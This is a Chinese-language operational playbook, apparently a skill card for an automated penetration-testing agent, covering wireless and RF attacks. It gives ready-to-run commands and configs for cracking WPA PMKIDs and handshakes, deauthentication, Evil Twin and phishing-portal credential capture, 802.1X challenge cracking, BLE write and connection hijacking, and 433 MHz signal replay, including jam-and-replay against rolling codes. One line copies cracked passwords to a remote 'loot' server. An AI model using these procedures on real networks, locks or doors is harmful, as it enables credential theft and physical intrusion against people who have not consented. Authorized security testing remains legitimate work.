---
name: wireless-rf
aliases: ["抓到握手包怎么跑密码", "企业wifi认证能拿到凭据吗", "433遥控能重放吗", "wps开着能pin进去吗", "现场有ble手环怎么测"]
description: >-
  无线与射频面在范围内时用。触发：目标有 WiFi SSID（企业 802.1X 或 PSK）、抓到 WPA 握手/PMKID、WPS 开启、
  现场有 BLE 设备（锁、灯、手环、医疗外设）、433/315 MHz 遥控（车库门、门铃、插座）、LoRa/Zigbee 网关。
  产出：PSK 明文或 EAP 凭据、Evil Twin 拿到的凭据、BLE/433 的读写或重放证明、无线作为内网入口的路径。
group: nonweb
chain_stage: ② 边界突破·无线面
absorbed:
  - RF-WIRELESS §1 SDR 基础 / §3 WiFi 深化（12–18）/ §5 无线作为入口
  - wifi-wireless / wireless-protocol-security / wireless-security
  - PMKID 与四次握手、hostapd-mana Evil Twin、hostapd-wpe 802.1X、BLE GATT 与 433 OOK
version: 1.0.0
---

# 无线与射频（PMKID、Evil Twin、802.1X、BLE 与 433）

## 一、触发信号
- WiFi：扫描出企业 SSID 且 `iw dev wlan0 scan` 的 RSN 段含 `Authentication suites: IEEE 802.1X`（企业）或 `PSK`（个人）；`WPS: Yes`；同 SSID 多个 BSSID（多 AP 漫游）。
- 握手面：`airodump-ng` 出现 `WPA handshake:` 或 `PMKID` 列非空；客户端反复重连。
- 射频面：`rtl_power` 扫出 433.92 / 315 / 868 / 915 MHz 有能量台阶；`rtl_433` 自动识别出门铃/车库门/气象站协议。
- BLE：`hcitool lescan` 出现目标 MAC 与广播名；`bettercap ble.show` 列出可连接设备；设备有 `write-no-response` 特征值。
- 蜂窝/专网：`gr-gsm` 扫到 GSM 频点（只收）、LoRa 网关 MQTT 上有 `gateway/+/rx` 主题。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 拿到 PSK 明文 / EAP 的 challenge-response 且离线破开 / Evil Twin 收到凭据 / BLE 写入引发设备物理动作 / 433 重放触发目标动作 | 三项齐：入口、离线或在线结果、可复现证据（hash 文件、creds 文件、截图/录像） |
| `unverified` | 抓到握手或 PMKID、抓到 EAP 的 challenge，未破开；或 BLE 枚举出服务但没写成功 | 有素材无明文 |
| `hint` | 只扫到 SSID/BSSID、只看到设备广播，未抓到任何可破素材 | 记"无线面存在" |
| `false-positive` | “抓到握手”实为 deauth 后的空包、hashcat 报 `Token length exception`、Evil Twin 客户端从未关联、433 重放对应滚动码（无效） | 素材不可用即判假 |

硬门槛：无线面的成果必须是**离线可复核的素材**（`.22000` / `.hc22000` 文件 + `hashcat --show` 输出）或**物理动作录像**。"看到 SSID"一律不算。
## 三、命令
### 3.1 准备（网卡能力决定能打哪几条）
```bash
sudo airmon-ng check kill && sudo airmon-ng start wlan0      # 需要 monitor+注入：AR9271 / MT7612U / MT7921AU
iw dev wlan0mon info | head -6                                # 确认 type monitor
sudo iw dev wlan0mon set channel 6                            # 锁信道（5G/6G 需网卡支持）
sudo airodump-ng wlan0mon --band abg -w scan                  # 一次看全 2.4/5/6G
```
### 3.2 PMKID（首选：不需要等客户端，也不需要 deauth）
```bash
# hcxdumptool 6.x
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=3 --tot=180
# hcxdumptool 7.x（参数改名）
sudo hcxdumptool -i wlan0mon -w pmkid.pcapng --rds=1 -c 1,6,11,36,44,149

hcxpcapngtool -o hash.22000 -E essid.txt pmkid.pcapng
hashcat -m 22000 hash.22000 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule -w 4
hashcat -m 22000 hash.22000 -a 3 '?d?d?d?d?d?d?d?d'          # 8 位纯数字：手机号段/生日先跑
hashcat -m 22000 hash.22000 --show | tee cracked.txt && scp cracked.txt <VPS>:/loot/wifi-<CASE>.txt
```
判据：`hcxpcapngtool` 输出 `PMKID(s) written to hash.22000`，每行形如 `WPA*01*<PMKID>*<AP MAC>*<STA MAC>*<ESSID hex>***`；`hashcat` 出 `Status: Cracked` 后 `--show` 给 `hash:明文`。
```bash
# PMKID 抓不到时退回四次握手（需要 deauth 触发重连）
sudo airodump-ng -c 6 --bssid <AP_MAC> -w hs wlan0mon
sudo aireplay-ng -0 5 -a <AP_MAC> -c <STA_MAC> wlan0mon
hcxpcapngtool -o hs.22000 hs-01.cap && hashcat -m 22000 hs.22000 rockyou.txt
```
### 3.3 Evil Twin（PSK 与 EAP 一条配置通吃）
```bash
cat > mana.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=<SSID>
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-mana/hostapd.eap_user
auth_server_addr=127.0.0.1
auth_server_port=1812
auth_server_shared_secret=radsec
mana_wpe=1
mana_eapsuccess=1
mana_credout=/tmp/mana_creds.txt
enable_mana=1
EOF
printf 'interface=wlan1\ndhcp-range=10.0.0.10,10.0.0.200,12h\ndhcp-option=3,10.0.0.1\ndhcp-option=6,10.0.0.1\naddress=/#/10.0.0.1\n' > dnsmasq.conf
sudo hostapd-mana mana.conf -dd
sudo dnsmasq -C dnsmasq.conf --no-daemon
```
```bash
# 钓鱼门户路线（PSK 线最有效）
sudo wifiphisher -i wlan0 -e "<SSID>" -p firmware-upgrade --handshake-capture hs.pcap
sudo wifiphisher -i wlan0 -e "<SSID>" -p oauth-login -nJ        # -nJ 不干扰，等客户端自己来
sudo bettercap -iface wlan1                                     # set wifi.ap.ssid <SSID> / wifi.ap on
```
判据：`/tmp/mana_creds.txt` 出现 `username: password` 行（EAP 线），或 wifiphisher 面板显示提交的 PSK（PSK 线），或客户端自动连上并弹门户 = 诱导成立。
### 3.4 企业 WiFi（802.1X）：抓 challenge 再离线破
```bash
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf -dd
# 客户端连上后终端打印：username: CORP\alice / challenge: 1f:2e:.. / response: 3a:4b:..
sudo asleap -C 1f:2e:3d:4c:5b:6a:79:88 -R 3a:4b:5c:6d:7e:8f:90:a1:b2:c3:d4:e5:f6:07:18:29 \
  -W /usr/share/wordlists/rockyou.txt

git clone https://github.com/s0lst1c3/eaphammer && cd eaphammer && sudo ./kali-setup
sudo ./eaphammer -i wlan1 --essid <SSID> --auth wpa-eap --creds
hashcat -m 5500 ntlmv1.txt /usr/share/wordlists/rockyou.txt      # 行格式：user::domain:LM:NT:challenge
```
判据：`hostapd-wpe` 打出 challenge/response 对 = 拿到可离线破素材；`asleap` 输出 `password: <明文>` = 破开。客户端只做 EAP-TLS（双向证书）时日志里只有 `TLS alert`，一个 challenge 都拿不到——这是这条路的硬边界，转 3.5 的 Karma 或直接打 RADIUS 服务器。
### 3.5 BLE：枚举 → 读 → 写
```bash
sudo hcitool lescan --duplicates                     # 目标 MAC + 广播名
sudo hcitool lecc AA:BB:CC:DD:EE:FF
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary                                            # 列 service
> characteristics                                    # 看 handle 与属性：0x08=write，0x04=write-no-response
> char-read-hnd 0x0016
> char-write-req 0x0018 01                           # 带响应写
> char-write-cmd 0x0018 01                           # 不带响应写（门锁/灯常用）
> notify 0x0019 on                                   # 订阅通知，读状态变化

sudo bettercap -iface hci0                           # ble.recon on → ble.show → ble.enum → ble.write
btlejack -d /dev/ttyACM0 -s                           # 扫出 Access Address 与 CRCInit
btlejack -d /dev/ttyACM0 -f 0xaf9a51d6 -s             # 锁 AA 嗅探，导出 pcap
btlejack -d /dev/ttyACM0 -f 0xaf9a51d6 -c             # -c 劫持连接（接管原主机）
```
判据：`characteristics` 出现 `0x08`/`0x04` = 可写；写入后设备物理动作（锁舌动、灯变色、电机转）即通。劫持成功：原主机掉线且从机 ACK 我们的 LL 帧（btlejack 打 `CRC OK`）。
### 3.6 433 / 315 MHz：先存 IQ，再解协议，最后回放
```bash
rtl_433 -f 433.92M -s 1024k -A                        # -A 分析模式：把未知信号打成脉冲
rtl_433 -f 433.92M -F json -M level -M noise          # 带电平与噪声底，方便定阈值
rtl_sdr -f 433920000 -s 2048000 -g 40 -n 4096000 key1.cu8   # 按一次键录 2 秒
csdr convert_u8_f < key1.cu8 > key1.cf32
inspectrum -r 2048000 -c 433920000 key1.cf32          # 看 burst 起止与调制形状（OOK 典型 10–40 ms）
urh                                                    # GUI：Import → Automatic modulation → Autodecode
urh_cli -project gate.complex -import key1.cu8 -export key1_bits.txt
# 回放（HackRF）
hackrf_transfer -t key1.iq -f 433920000 -s 2000000 -x 40 -a 1 -R    # -R 循环发射
# YARD Stick One / rfcat
rfcat -r
d.setFreq(433920000); d.setMdmModulation(MOD_ASK_OOK); d.setMdmDRate(2000); d.setMaxPower()
d.RFxmit(b'\xaa\xaa\xaa\xaa\xaa\x8e\xe8\xee\x8e\xee\xe8\xe0' * 6)
```
判据：目标动作（门开、铃响、插座咔哒）出现即通。**滚动码判据**：同一按键连录两次，解出的 payload 不同（HCS301/Keeloq，计数器在跳），此时重放第一次的帧无效——改干扰+重放（先压住遥控器上行，再放刚抓到那帧），或直接打接收端的配对模式。
### 3.7 无线当入口（PSK 之后是平地）
```bash
# 拿到 PSK 后接入并看内网
sudo wpa_supplicant -i wlan0 -c <(wpa_passphrase "<SSID>" "<PSK>") -B
sudo dhclient wlan0 && ip -4 a show wlan0
ip route; cat /etc/resolv.conf
nmap -sn <TARGET>/24                                   # 无线侧常见与办公网同段
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| PSK 明文 | 接入后当内网起点 | `internal-pivot-scan`、`tunnel-c2` |
| EAP 的域账号明文 | 域内枚举与喷洒 | `ad-domain-dominance` |
| Evil Twin 收到的域凭据 | 直接登录 VPN/邮件 | `vpn-edge-appliance`、`exchange-mail` |
| 无线侧可达管理网 | 打 AP 控制器与网络设备 | `network-security-device` |
| BLE 写入能力 | 物理控制取证（门锁、闸机） | 本卡 §3.5 |
| 433 重放成功 | 近场进入路线（配合物理社工） | 本卡 §3.6 |
## 五、常见假阴性（这几条最容易判成"破不了"）
1. **没抓到 PMKID 就判"AP 不支持"**：PMKID 只在客户端发起关联时由 AP 下发，冷场时抓不到；先用 `airodump-ng` 等到有客户端上线，或退回四次握手路线。`hcxdumptool` 的 `--tot` 给到 180 秒以上再判定。
2. **`hashcat` 报 `Token length exception`**：`.22000` 必须由 `hcxpcapngtool` 生成且带 `-E`（ESSID），手工拼的 pcap 直接转换会缺字段。
3. **monitor 模式下信道没锁**：`hcxdumptool -c` 与 `airodump-ng -c` 的信道要和 AP 一致；5G/6G 还要网卡真的支持（`iw phy | grep -A5 'Band 4'`）。
4. **deauth 打了没反应就判"打不动"**：AP 的 RSN 里 `MFPC=1`（802.11w 强制）时 deauth 被丢弃，掉线率不升；此时改 CSA（`mdk4 wlan0mon w -c 6`）或等客户端自然重连。
5. **Evil Twin 客户端不连就判"这招不行"**：客户端校验证书（PEAP + CA 校验 + 域名）时会直接 deauth；转 802.1X 中继（把 EAP 转发给真 RADIUS）或 Karma（等客户端自己报历史 SSID）。
6. **BLE 写入被拒就判"无漏洞"**：从机开 LE Secure Connections 且已绑定时会 `LL_TERMINATE` 拒绝；先用未绑定通道读，或对未绑定特征值下手。
7. **433 解出乱码判"设备不支持"**：先跑 `rtl_433 -A` 看是不是 PWM/PPM 以外的调制（FSK 需要 `-m` 与不同 `-s`），再换 URH 的自动调制识别。
## 六、清理与留痕
- 关射频：`sudo airmon-ng stop wlan0mon`、停 `hostapd-mana` / `dnsmasq` / `wifiphisher` / `bettercap` / `btlejack`；确认没有残留 AP 在广播目标 SSID（这是最容易被现场发现的痕迹）。
- 恢复接口：`sudo systemctl restart NetworkManager`，把改过的 MAC/信道还原。
- 音频与视频证据：只留证据片段（10–30 s），不外传；落 `runs/rf-<case>/`。
- 交付素材：`.22000` 文件、`hashcat --show` 输出、`/tmp/mana_creds.txt`、`asleap` 输出、BLE 写入前后状态截图、433 重放录像。缺素材的结论一律按 `unverified` 记。
- 频率合规：发射类操作（Evil Twin 广播、433 重放）只在演练授权的时间窗与场地内做，操作时间与地点写进记录。
## 七、与相邻卡的分工
本卡只做"空口这一层"：抓素材、破口令、拿凭据、证明物理动作。接入之后的内网铺面交 `internal-pivot-scan` 与 `tunnel-c2`；拿到的域账号交 `ad-domain-dominance`；通过无线摸到的 AP 控制器与管理网设备交 `network-security-device`；射频侧固件提取（路由器、IoT 固件）交 `hardware-firmware` 等价卡；LoRa/Zigbee 网关之后的 MQTT 数据面交 `voip-print-iot` 的 §3.4。
